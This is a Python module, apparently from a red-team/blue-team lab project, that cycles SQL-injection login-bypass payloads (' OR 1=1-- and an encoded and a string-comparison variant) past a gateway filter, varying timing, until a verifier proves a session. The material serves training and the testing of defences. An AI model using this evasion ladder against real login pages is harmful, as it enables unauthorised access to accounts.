"""Red adapts when a request is blocked (SRS E01-01), and Blue learns from it (SRS E02-01).

The honesty rule of the Red project still holds: a variant is reported only when the deterministic verifier
proves it. Getting an HTTP 200 past the gateway is not proof; a login is proven only by a real session token.
So evasion changes WHICH request is sent, never whether we believe the result. An apparent success that cannot
be verified is dropped, exactly the case the handout asks us to reject.
"""
from urllib.parse import quote

from agent.evasion import classify_response

# For the login bypass, three kinds of change the handout names: encoding, then a different technique.
# The first two are caught by the virtual patch after it undoes the encoding; the third (a string comparison
# instead of 1=1) is a real gap in that one signature, so it reaches the shop and the verifier can prove it.
def login_ladder(raw="' OR 1=1--"):
    return [
        {"how": "the original payload", "payload": raw, "timing": 0.0},
        {"how": "URL-encoded", "payload": quote(raw, safe=""), "timing": 0.3},
        {"how": "a string comparison instead of 1=1", "payload": "' OR 'x'='x'--", "timing": 0.6},
    ]


def adapt(send, ladder, verify, *, record, sleep=lambda s: None):
    """Try each variant until one is BOTH accepted by the gateway AND verified.

    send(payload) -> the gateway response
    verify(payload, response) -> a VerifyResult (its .verified says whether the exploit is proven)
    record(step) -> called for every attempt, so the journal shows the whole adaptation

    Returns (winning variant dict, VerifyResult) or (None, last VerifyResult). Never reports an unverified hit.
    """
    last = None
    for step in ladder:
        sleep(step["timing"])  # vary the timing between tries
        response = send(step["payload"])
        kind = classify_response(response)
        last = verify(step["payload"], response) if kind == "ok" else None
        proven = bool(last and last.verified)
        record({**step, "result": "blocked" if kind != "ok" else "verified" if proven else "accepted but not proven"})
        if proven:
            return step, last
    return None, last
